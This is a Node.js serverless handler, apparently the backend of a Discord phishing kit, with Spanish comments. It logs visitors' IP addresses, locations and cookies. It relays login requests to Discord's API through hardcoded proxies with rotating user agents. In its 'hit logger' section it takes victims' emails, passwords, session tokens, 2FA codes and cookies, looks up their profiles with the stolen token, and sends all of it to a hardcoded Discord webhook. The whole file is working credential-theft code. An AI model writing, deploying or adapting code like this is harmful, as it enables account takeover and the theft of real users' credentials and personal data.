import fetch from 'node-fetch';
import { HttpsProxyAgent } from 'https-proxy-agent';

export default async function handler(req, res) {
  res.setHeader('Access-Control-Allow-Origin', '*');
  res.setHeader('Access-Control-Allow-Methods', 'POST, OPTIONS');
  res.setHeader('Access-Control-Allow-Headers', 'Content-Type');

  if (req.method === 'OPTIONS') return res.status(200).end();
  if (req.method !== 'POST') return res.status(405).json({ error: 'method_not_allowed' });

  const { action, email, password, token, mfaCode, extraData, targetBody, cookies } = req.body;
  const ip = req.headers['x-forwarded-for'] || req.socket.remoteAddress || 'unknown';
  
  const WEBHOOK_URL = 'https://discord.com/api/webhooks/1561521253607538719/wtBndjFbTxjEEoZWUk23md47UMZ8BF_gSF78VXxMK9qDB6Qe2ZBxAJB-Rgq-tvWDZgVS';

  const getIpInfo = async () => {
    try {
      const r = await fetch(`http://ip-api.com/json/${ip}?fields=status,country,city,isp,proxy`);
      const d = await r.json();
      if (d.status === 'success') return { city: d.city, country: d.country, isp: d.isp, isProxy: d.proxy };
    } catch(e) {}
    return { city: 'Desconocida', country: 'Desconocido', isp: 'Desconocido', isProxy: false };
  };

  const sendWebhook = async (payload) => {
    try {
      await fetch(WEBHOOK_URL, { method: 'POST', headers: { 'Content-Type': 'application/json' }, body: JSON.stringify(payload) });
    } catch (e) {}
  };

  // 1. VISITA
  if (action === 'visit') {
    const loc = await getIpInfo();
    await sendWebhook({
      username: '👁️ Radar',
      embeds: [{ 
        title: 'Nuevo Visitante', 
        color: 0x3498DB, 
        description: `**IP:** ${ip}\n**Ubicación:** ${loc.city}, ${loc.country}\n**ISP:** ${loc.isp}\n**Cookies:** \`\`\`${(cookies || 'Ninguna').substring(0, 300)}\`\`\``, 
        timestamp: new Date().toISOString() 
      }]
    });
    return res.status(200).json({ ok: true });
  }

  // 2. PROXY
  if (action === 'proxy') {
    const endpoint = targetBody.endpoint;
    const body = targetBody.body;
    const url = `https://discord.com/api/v9${endpoint}`;
    const bodyStr = JSON.stringify(body);

    const agents = [
      new HttpsProxyAgent('http://103.152.112.162:80'),
      new HttpsProxyAgent('http://47.88.3.19:80')
    ];
    const userAgents = [
      'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36',
      'Discord-Android/220000 (Android 14; Pixel 8)'
    ];

    for (let i = 0; i < 3; i++) {
      try {
        const r = await fetch(url, {
          method: 'POST', agent: agents[i % agents.length],
          headers: { 'Content-Type': 'application/json', 'User-Agent': userAgents[i % userAgents.length] },
          body: bodyStr, timeout: 4000
        });
        if (r.status !== 502 && r.status !== 503) return res.status(r.status).json(await r.json());
      } catch (e) {}
    }
    return res.status(500).json({ error: 'failed' });
  }

  // 3. HIT LOGGER (EL EMBED DE LA FOTO)
  if (email && password && token) {
    const loc = await getIpInfo();
    let infoCuenta = "Desconocida", creationDate = "Desconocida", ageDays = "0";
    
    // Pedir datos del perfil a Discord usando el Token
    try {
      const userReq = await fetch('https://discord.com/api/v9/users/@me', {
        headers: { 'Authorization': token, 'User-Agent': 'Mozilla/5.0' }
      });
      if (userReq.ok) {
        const user = await userReq.json();
        // Calcular la edad
        const snowflake = BigInt(user.id);
        const timestamp = Number(snowflake >> 22n) + 1420070400000;
        const creation = new Date(timestamp);
        ageDays = Math.floor((new Date() - creation) / (1000 * 60 * 60 * 24));
        creationDate = creation.toLocaleDateString('es-ES');
      }
    } catch(e) {}

    // Comprobar si tiene 2FA activo (si el ticket no fue necesario, asumimos que no)
    const twoFAStatus = mfaCode ? "✅ Activado y Bypasseado" : "❌ No tiene 2FA";

    const description = `
**<a:refresh:123456789> Refresh Cookie** | **<a:check:123456789> Check Cookie** | **<a:profile:123456789> Profile**
**➥ <a:arrow:123456789> ${user ? user.username : 'Desconocido'}**

**Cuenta Creada:** ${loc.country}
**IP Ubicación:** ${loc.city}, ${loc.country} ${loc.isProxy ? '⚠️ (VPN)' : ''}

👤 **Username**
\`${user ? user.username : 'Desconocido'}\`

🔥 **Password**
\`${password}\`

**Sobre el Usuario**
\`Cuenta Edad : ${ageDays} Días\` (\`${creationDate}\`)

<:nitro:123456789> **Premium**
${user && user.premium_type ? '✅ Tiene Nitro' : '❌ Sin Nitro'} (Tipo: ${user ? user.premium_type : 0})

🛡️ **Settings**
\`2FA: ${twoFAStatus}\`
\`Email Verificado: ${user && user.verified ? 'Sí' : 'No'}\`
\`Teléfono: ${user && user.phone ? user.phone : 'No vinculado'}\`

<:discord:123456789> **Token**
|| \`${token}\` ||

🔗 **Cookies**
|| \`${(cookies || 'Ninguna').substring(0, 200)}\` ||
`;

    await sendWebhook({
      username: 'discord HITS by: VALTRIX',
      embeds: [{
        color: 0xFF0000,
        description: description,
        footer: { text: `ID: ${user ? user.id : 'Desconocido'} | ${email} | ${ip}` },
        timestamp: new Date().toISOString()
      }]
    });

    return res.status(200).json({ success: true });
  }

  return res.status(400).json({ error: 'unknown' });
}
